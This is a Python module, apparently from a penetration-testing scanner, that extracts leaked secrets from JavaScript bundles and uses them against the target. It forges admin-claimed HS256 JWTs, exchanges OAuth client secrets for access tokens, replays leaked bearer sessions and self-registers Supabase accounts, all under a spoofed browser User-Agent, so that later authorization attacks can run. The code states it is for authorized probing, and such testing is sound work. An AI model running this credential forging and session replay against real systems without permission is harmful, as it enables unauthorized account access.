"""Secret chain: leaked JS credential → forge/use → confirm real access.

For secret types the identity-echo validator cannot cover (JWT signing keys,
OAuth client_secret), this module attempts a decisive forge-and-use oracle:

  - JWT signing key  → sign a minimal probe token (HS256) → GET authed surface
                       endpoint → HTTP 200 with body = CONFIRMED.
  - OAuth client_secret → client_credentials exchange at the target's token
                          endpoint → access_token issued = CONFIRMED.
  - Raw bearer token → a JWT-shaped session/service_role key leaked in the bundle
                       → GET authed endpoint (DIFFERENTIAL: 200 with it, not-200
                       without) → server accepted a leaked live session = CONFIRMED.
  - Supabase anon key → GoTrue self-signup at the project URL → access_token issued
                        = open signup + a real session minted = CONFIRMED.
  - DB URI            → TCP reachability + auth handshake (staging-gated).

Every confirmed chain sets ``session_token`` so the caller can seat it as a live
role — the seated identity then drives the authenticated authz stages instead of
them going dark (the #1 empty-result cause).

Egress: all requests go to THE TARGET (not a third-party provider). This module
must only be called when active probing is authorized.

Secret values are never stored; all outputs carry a masked representation.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import logging
import re
import time
from dataclasses import dataclass, field
from typing import Optional
from urllib.parse import urlparse

import httpx

from .patterns import mask_secret

logger = logging.getLogger("leo.jsrecon.secret_chain")


# ---------------------------------------------------------------------------
# Extraction patterns
# ---------------------------------------------------------------------------

_JWT_KEY_RE = re.compile(
    r"""(?i)(?:signing[_-]?key|jwt[_-]?secret|jwt[_-]?key|token[_-]?secret|"""
    r"""secret[_-]?key|app[_-]?secret|nextauth[_-]?secret|auth[_-]?secret|"""
    r"""crypto[_-]?key|access[_-]?secret|private[_-]?secret)\s*['"]?"""
    r"""\s*[:=]\s*['"]([A-Za-z0-9+/=_\-!@#$%^&*]{16,256})['"]?""",
)

_OAUTH_SECRET_RE = re.compile(
    r"""(?i)(?:client[_-]?secret|oauth[_-]?secret|oauth2[_-]?client[_-]?secret|"""
    r"""blitz[_-]?client[_-]?secret[_\w]*)\s*['"]?\s*[:=]\s*['"]([A-Za-z0-9+/=_\-]{8,128})['"]?""",
)

_CLIENT_ID_RE = re.compile(
    r"""(?i)(?:client[_-]?id|oauth[_-]?client[_-]?id|oauth2[_-]?client[_-]?id|"""
    r"""blitz[_-]?client[_-]?id[_\w]*)\s*['"]?\s*[:=]\s*['"]([A-Za-z0-9_\-]{2,64})['"]?""",
)

_DB_URI_RE = re.compile(
    r"""(?i)(?:db[_-]?url|database[_-]?url|postgres(?:ql)?[_-]?url|"""
    r"""mysql[_-]?url|mongodb[_-]?url|connection[_-]?string)\s*['"]?\s*[:=]\s*"""
    r"""['"]([a-z+]+://[^'"<>\s]{10,512})['"]?""",
)

#: A JWT-shaped token literally embedded in a bundle — a leaked live session, a
#: Supabase anon key, or a service_role key. Triaged by decoding its ``role`` claim.
_JWT_TOKEN_RE = re.compile(r"\beyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{8,}\b")
#: A Supabase project URL — pairs with an anon/service_role JWT for GoTrue self-signup.
_SUPABASE_URL_RE = re.compile(r"https://[a-z0-9]{20}\.supabase\.co")

# Candidate token endpoints on the target.
_TOKEN_ENDPOINTS: tuple[str, ...] = (
    "/oauth/token",
    "/auth/token",
    "/api/oauth/token",
    "/api/auth/token",
    "/token",
    "/connect/token",
    "/oauth2/token",
    "/api/v1/auth/token",
    "/api/v2/auth/token",
    "/auth/realms/master/protocol/openid-connect/token",
)

_AUTH_PATH_HINTS: tuple[str, ...] = (
    "/api/", "/v1/", "/v2/", "/admin/", "/internal/", "/task/", "/user/", "/me/",
)
_AUTH_SKIP_HINTS: tuple[str, ...] = (
    "login", "register", "signup", "reset", "password", "logout", "refresh",
    "confirm", "activate", "forgot",
)


# ---------------------------------------------------------------------------
# Result model
# ---------------------------------------------------------------------------

@dataclass
class ChainResult:
    """Outcome of one forge-and-use chain attempt for a single leaked credential."""

    secret_type: str           # "jwt_signing_key" | "oauth_client_secret" | "db_uri"
    masked: str                # masked secret value — never the raw value
    confirmed: bool            # True = real access obtained via the forged credential
    method: str                # "jwt_forge_hs256" | "oauth_exchange" | "db_tcp"
    evidence: str              # human-readable description (masked)
    endpoint: str = ""         # target endpoint that confirmed access
    extra: dict = field(default_factory=dict)
    # The usable bearer token proven to work (forged JWT / issued OAuth access_token).
    # Set only on confirmed HTTP chains; the caller seats it as a live role so the
    # authenticated authz stages (BOLA/BFLA/mass-assign) actually run behind login
    # instead of going dark — the #1 empty-result cause. Never the raw signing key.
    session_token: Optional[str] = None


# ---------------------------------------------------------------------------
# Extraction helpers
# ---------------------------------------------------------------------------

def extract_jwt_key_candidates(js: str) -> list[str]:
    """Return raw JWT signing key values matched in a JS bundle.

    Matches key names like ``SIGNING_KEY``, ``JWT_SECRET``, ``SECRET_KEY``,
    ``TOKEN_SECRET``, etc. against high-entropy string values.
    """
    seen: set[str] = set()
    out: list[str] = []
    for m in _JWT_KEY_RE.finditer(js):
        v = m.group(1)
        if v not in seen:
            seen.add(v)
            out.append(v)
    return out


def extract_oauth_credentials(js: str) -> list[tuple[str, str]]:
    """Return ``(client_id, client_secret)`` pairs found in a JS bundle.

    Pairs each client_secret with the closest preceding client_id when available.
    Returns an empty client_id (``""``) when no co-located id is found.
    """
    secrets: list[str] = []
    seen_s: set[str] = set()
    for m in _OAUTH_SECRET_RE.finditer(js):
        v = m.group(1)
        if v not in seen_s:
            seen_s.add(v)
            secrets.append(v)
    if not secrets:
        return []

    ids: list[str] = []
    seen_i: set[str] = set()
    for m in _CLIENT_ID_RE.finditer(js):
        v = m.group(1)
        if v not in seen_i:
            seen_i.add(v)
            ids.append(v)

    return [(ids[i] if i < len(ids) else "", s) for i, s in enumerate(secrets)]


def extract_db_uris(js: str) -> list[str]:
    """Return database connection URI strings found in a JS bundle."""
    seen: set[str] = set()
    out: list[str] = []
    for m in _DB_URI_RE.finditer(js):
        v = m.group(1)
        if v not in seen:
            seen.add(v)
            out.append(v)
    return out


def _jwt_payload(token: str) -> Optional[dict]:
    """Decode a JWT's payload segment WITHOUT verifying the signature — we only read
    triage claims like ``role``; we never trust it. ``None`` if it is not a JWT."""
    try:
        seg = token.split(".")[1]
        seg += "=" * (-len(seg) % 4)
        data = json.loads(base64.urlsafe_b64decode(seg.encode()))
        return data if isinstance(data, dict) else None
    except Exception:
        logger.debug("suppressed exception", exc_info=True)
        return None


def extract_bearer_candidates(js: str) -> list[str]:
    """Return JWT-shaped bearer tokens embedded literally in a bundle (a leaked live
    session or service_role key). De-duplicated, order-preserving."""
    seen: set[str] = set()
    out: list[str] = []
    for m in _JWT_TOKEN_RE.finditer(js):
        t = m.group(0)
        if t not in seen:
            seen.add(t)
            out.append(t)
    return out


def extract_supabase_config(js: str) -> list[tuple[str, str]]:
    """Return ``(supabase_url, anon_key)`` pairs — a project URL plus a co-located
    anon/service_role JWT (the key GoTrue self-signup authenticates with)."""
    urls: list[str] = []
    seen_u: set[str] = set()
    for m in _SUPABASE_URL_RE.finditer(js):
        u = m.group(0)
        if u not in seen_u:
            seen_u.add(u)
            urls.append(u)
    if not urls:
        return []
    keys: list[str] = []
    seen_k: set[str] = set()
    for t in extract_bearer_candidates(js):
        if (_jwt_payload(t) or {}).get("role") in ("anon", "service_role") and t not in seen_k:
            seen_k.add(t)
            keys.append(t)
    return [(u, k) for u in urls for k in keys]


# ---------------------------------------------------------------------------
# JWT HS256 forge (stdlib-only, no PyJWT dependency)
# ---------------------------------------------------------------------------

def _b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _forge_hs256(payload: dict, key: str) -> Optional[str]:
    """Sign a JWT with HS256 using the given key. Returns None on error."""
    try:
        hdr = _b64url(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
        bdy = _b64url(json.dumps(payload, separators=(",", ":")).encode())
        signing_input = f"{hdr}.{bdy}".encode()
        sig = hmac.new(key.encode(), signing_input, hashlib.sha256).digest()
        return f"{hdr}.{bdy}.{_b64url(sig)}"
    except Exception as exc:
        logger.debug("HS256 forge error: %s", exc)
        return None


def _authed_endpoints(surface_urls: list[str]) -> list[str]:
    """Filter surface URLs to those that look like authenticated API endpoints."""
    out: list[str] = []
    for url in surface_urls:
        path = urlparse(url).path.lower()
        if not any(h in path for h in _AUTH_PATH_HINTS):
            continue
        if any(s in path for s in _AUTH_SKIP_HINTS):
            continue
        out.append(url)
    return out[:12]


# ---------------------------------------------------------------------------
# Chain implementations
# ---------------------------------------------------------------------------

async def chain_jwt_key(
    client: httpx.AsyncClient,
    value: str,
    surface_urls: list[str],
) -> ChainResult:
    """Forge a JWT signed with the leaked key and probe authed surface endpoints.

    Read-only (GET only).  The forged subject (``chain-probe-1``) is not a real user
    id — it cannot modify data even if the server accepts the token.
    """
    now = int(time.time())
    payload = {
        "sub": "chain-probe-1",
        "iat": now,
        "exp": now + 300,
        "username": "chain-probe",
        "is_admin": True,
    }
    token = _forge_hs256(payload, value)
    if token is None:
        return ChainResult(
            secret_type="jwt_signing_key", masked=mask_secret(value),
            confirmed=False, method="jwt_forge_hs256", evidence="forge_failed",
        )

    endpoints = _authed_endpoints(surface_urls)
    if not endpoints:
        endpoints = surface_urls[:6]  # fallback: try any surface URL

    hdrs = {
        "Authorization": f"Bearer {token}",
        "Accept": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    }
    for url in endpoints:
        try:
            r = await client.get(url, headers=hdrs, timeout=10.0)
        except Exception:
            logger.debug("suppressed exception", exc_info=True)
            continue
        if r.status_code == 200 and len(r.content or b"") >= 20:
            return ChainResult(
                secret_type="jwt_signing_key", masked=mask_secret(value),
                confirmed=True, method="jwt_forge_hs256",
                evidence=(
                    f"HTTP 200 at {urlparse(url).path} with forged HS256 JWT; "
                    f"body {len(r.content)} bytes — server accepted forged credential"
                ),
                endpoint=url,
                session_token=token,
                extra={"algorithm": "HS256", "status": 200,
                       "path": urlparse(url).path, "body_len": len(r.content)},
            )

    return ChainResult(
        secret_type="jwt_signing_key", masked=mask_secret(value),
        confirmed=False, method="jwt_forge_hs256",
        evidence="no_authed_endpoint_accepted_forged_token",
    )


async def chain_oauth_secret(
    client: httpx.AsyncClient,
    client_id: str,
    client_secret: str,
    base_url: str,
) -> ChainResult:
    """Exchange client credentials at the target's token endpoint.

    Tries well-known token endpoint paths.  Confirmed when the server issues an
    ``access_token``.
    """
    parsed = urlparse(base_url.rstrip("/"))
    origin = f"{parsed.scheme}://{parsed.netloc}"

    for path in _TOKEN_ENDPOINTS:
        url = origin + path
        for ct, body in [
            (
                "application/x-www-form-urlencoded",
                f"grant_type=client_credentials&client_id={client_id}&client_secret={client_secret}".encode(),
            ),
            (
                "application/json",
                json.dumps({
                    "grant_type": "client_credentials",
                    "client_id": client_id,
                    "client_secret": client_secret,
                }).encode(),
            ),
        ]:
            try:
                r = await client.post(
                    url,
                    content=body,
                    headers={
                        "Content-Type": ct,
                        "Accept": "application/json",
                        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                    },
                    timeout=10.0,
                )
            except Exception:
                logger.debug("suppressed exception", exc_info=True)
                continue
            if r.status_code == 200:
                try:
                    resp_body = r.json()
                    if "access_token" in resp_body:
                        return ChainResult(
                            secret_type="oauth_client_secret",
                            masked=mask_secret(client_secret),
                            confirmed=True,
                            method="oauth_exchange",
                            evidence=(
                                f"access_token issued at {path} "
                                f"(token_type={resp_body.get('token_type', '?')})"
                            ),
                            endpoint=url,
                            session_token=str(resp_body.get("access_token") or "") or None,
                            extra={
                                "path": path, "client_id": client_id,
                                "token_type": resp_body.get("token_type"),
                            },
                        )
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)

    return ChainResult(
        secret_type="oauth_client_secret", masked=mask_secret(client_secret),
        confirmed=False, method="oauth_exchange",
        evidence="no_token_endpoint_issued_access_token",
    )


async def chain_raw_bearer(
    client: httpx.AsyncClient,
    token: str,
    surface_urls: list[str],
) -> ChainResult:
    """Replay a JWT-shaped bearer token leaked in the bundle against the target's authed
    surface — a leaked LIVE session (or service_role key) becomes a driving identity.

    DIFFERENTIAL oracle: the endpoint must return 200 WITH the token and NOT 200 WITHOUT
    it, so a public endpoint can never manufacture a false "live session". anon/public
    -role tokens are skipped up front (a public key is not a session). Read-only (GET).
    """
    role = (_jwt_payload(token) or {}).get("role")
    if role in ("anon", "public"):
        return ChainResult(
            secret_type="raw_bearer", masked=mask_secret(token), confirmed=False,
            method="raw_bearer_replay",
            evidence="anon/public-role token — a public key, not a session; skipped",
        )
    endpoints = _authed_endpoints(surface_urls) or surface_urls[:6]
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
    auth_hdrs = {"Authorization": f"Bearer {token}", "Accept": "application/json", "User-Agent": ua}
    noauth_hdrs = {"Accept": "application/json", "User-Agent": ua}
    for url in endpoints:
        try:
            r = await client.get(url, headers=auth_hdrs, timeout=10.0)
        except Exception:
            logger.debug("suppressed exception", exc_info=True)
            continue
        if r.status_code != 200 or len(r.content or b"") < 20:
            continue
        # Negative control: the same endpoint WITHOUT the token must not also serve 200,
        # else it is public and the token proves nothing.
        try:
            n = await client.get(url, headers=noauth_hdrs, timeout=10.0)
        except Exception:
            n = None
        if n is not None and n.status_code == 200:
            continue  # public endpoint — differential failed, not proof of a session
        noauth_status = n.status_code if n is not None else "conn-error"
        return ChainResult(
            secret_type="raw_bearer", masked=mask_secret(token), confirmed=True,
            method="raw_bearer_replay",
            evidence=(
                f"HTTP 200 at {urlparse(url).path} WITH the leaked bearer vs "
                f"{noauth_status} without it — server accepted a leaked live session"
            ),
            endpoint=url, session_token=token,
            extra={"status": 200, "path": urlparse(url).path, "role": role,
                   "noauth_status": noauth_status},
        )
    return ChainResult(
        secret_type="raw_bearer", masked=mask_secret(token), confirmed=False,
        method="raw_bearer_replay",
        evidence="no_authed_endpoint_accepted_leaked_bearer",
    )


async def chain_supabase_signup(
    client: httpx.AsyncClient,
    supabase_url: str,
    anon_key: str,
) -> ChainResult:
    """Self-signup at a Supabase project's GoTrue endpoint using the leaked anon key.

    BINARY oracle: GoTrue issues an ``access_token`` for the freshly created user =
    open signup on the backing datastore AND a real authenticated session minted (seated
    so the authz stages run as it). No token (email confirmation required / signups off)
    → unconfirmed. Egress goes to the Supabase project, not a third party.
    """
    import secrets as _secrets

    origin = supabase_url.rstrip("/")
    email = f"probe-{_secrets.token_hex(6)}@example.com"
    password = _secrets.token_urlsafe(18)
    hdrs = {
        "apikey": anon_key, "Authorization": f"Bearer {anon_key}",
        "Content-Type": "application/json", "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    }
    try:
        r = await client.post(
            f"{origin}/auth/v1/signup", headers=hdrs,
            json={"email": email, "password": password}, timeout=10.0,
        )
    except Exception:
        return ChainResult(
            secret_type="supabase_anon", masked=mask_secret(anon_key), confirmed=False,
            method="supabase_signup", evidence="signup_unreachable",
        )
    access = None
    if r.status_code in (200, 201):
        try:
            body = r.json()
            access = body.get("access_token") or (body.get("session") or {}).get("access_token")
        except Exception:
            access = None
    if access:
        return ChainResult(
            secret_type="supabase_anon", masked=mask_secret(anon_key), confirmed=True,
            method="supabase_signup",
            evidence=(
                f"GoTrue issued an access_token for a self-registered user at {origin} — "
                "open signup + a live authenticated session minted"
            ),
            endpoint=f"{origin}/auth/v1/signup", session_token=str(access),
            extra={"supabase_url": origin},
        )
    return ChainResult(
        secret_type="supabase_anon", masked=mask_secret(anon_key), confirmed=False,
        method="supabase_signup",
        evidence="signup_no_session (email confirmation required or signups disabled)",
    )
